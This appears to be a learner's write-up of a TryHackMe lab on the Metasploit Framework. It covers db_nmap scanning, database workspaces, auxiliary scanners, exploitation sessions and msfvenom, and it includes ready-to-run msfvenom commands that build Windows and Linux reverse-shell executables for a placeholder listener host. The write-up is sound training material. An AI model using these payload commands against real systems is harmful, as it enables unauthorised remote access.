# TryHackme

# TryHackMe: Metasploit: Exploitation

**Date:** 15-12-2026
**Room Link:** [https://tryhackme.com/room/metasploitexploitation](https://tryhackme.com/room/metasploitexploitation)

**Category:** Exploitation Basics / Scanning, Enumeration & Exploitation

---

## 🎯 Summary

Applying the **Metasploit Framework** end-to-end across a penetration testing workflow: running port and service scans (`db_nmap`), managing scan results and workspaces inside the Metasploit database, detecting vulnerabilities with auxiliary scanner modules, executing exploits to gain sessions, and generating custom standalone payloads with `msfvenom`.

---

## 🔑 Key Concepts & Notes

1. **Scanning & Enumeration:** Using Metasploit's built-in database-backed Nmap wrapper (`db_nmap`) to discover open ports, services, and versions while automatically storing results in the workspace.
2. **The Metasploit Database:** Using PostgreSQL-backed workspaces (`msfdb`) to organize targets, hosts, services, vulnerabilities, and credentials across engagements instead of losing track of scan outputs.
3. **Vulnerability Scanning:** Leveraging auxiliary scanner modules (such as SMB, HTTP, or service-specific scanners) to probe targets for misconfigurations and known weaknesses prior to exploitation.
4. **Exploitation & Sessions:** Selecting matching exploit modules and compatible payloads, configuring options (`RHOSTS`, `LHOST`, `LPORT`), launching exploits, and interacting with active shell or Meterpreter sessions.
5. **Msfvenom:** A standalone payload generator and encoder combining `msfpayload` and `msfencode` to create custom executables, scripts, or shellcode for delivery outside `msfconsole`.

---

## 🛠️ Commands, Modules & Msfvenom Flags

| Command / Tool | Syntax / Example | Description (কাজের বিবরণ) |
| --- | --- | --- |
| Database Status & Init | `msfdb status` / `msfdb init` | Checks or initializes the PostgreSQL database used by Metasploit |
| Database Nmap Scan | `db_nmap -sC -sV -oA scan <IP>` | Runs Nmap and automatically imports hosts/services into the active workspace |
| Workspace Management | `workspace -a lab_name` / `workspace` | Creates, lists, or switches between isolated project workspaces |
| View Hosts / Services | `hosts` / `services` / `vulns` | Queries discovered hosts, open ports/services, and logged vulnerabilities |
| Search Auxiliary Scanners | `search type:auxiliary scanner` | Finds non-exploit scanning and enumeration modules in Metasploit |
| Manage Active Sessions | `sessions -l` / `sessions -i 1` | Lists open sessions (`-l`) or interacts with session ID `1` (`-i`) |
| Generate Windows Payload | `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe` | Generates a standalone Windows reverse shell executable |
| Generate Linux / Web Payload | `msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o shell.elf` | Generates a custom Linux ELF payload (or `-f php` / `-f raw` for other formats) |
| List Msfvenom Formats/Payloads | `msfvenom -l payloads` / `msfvenom -l formats` | Lists available payloads, encoders, and output formats |

---

## 🚩 Flag / Lab Solution Notes

- **Task 1 (Introduction):** Read the room overview introducing practical exploitation workflows using Metasploit.
- **Task 2 (Scanning):**
    - Executed `db_nmap` scans against the target to identify open ports, running services, and version banners.
- **Task 3 (The Metasploit Database):**
    - Verified database connectivity (`msfdb status`), created/switched workspaces (`workspace`), and inspected stored results using `hosts` and `services`.
- **Task 4 (Vulnerability Scanning):**
    - Searched for and ran auxiliary scanner modules to identify actionable vulnerabilities or exposed services on the target.
- **Task 5 (Exploitation):**
    - Selected an appropriate exploit module and payload, configured `RHOSTS` and `LHOST`, launched the exploit (`exploit` / `run`), and interacted with the resulting session to retrieve the flag.
- **Task 6 (Msfvenom):**
    - Built custom payloads using `msfvenom` (specifying `-p`, `LHOST`, `LPORT`, `-f`, and `-o`) and set up a multi/handler listener in `msfconsole` (`exploit/multi/handler`) to catch incoming connections.
- **Task 7 (Summary):** Completed the Metasploit: Exploitation room overview.

---

## 💡 What I Learned

- How to run `db_nmap` and organize reconnaissance data inside Metasploit database workspaces using `hosts` and `services`.
- How to move from auxiliary vulnerability scanning to exploitation and session management (`sessions -l` / `sessions -i`).
- How to generate tailored payloads with `msfvenom` and handle incoming connections with `exploit/multi/handler`.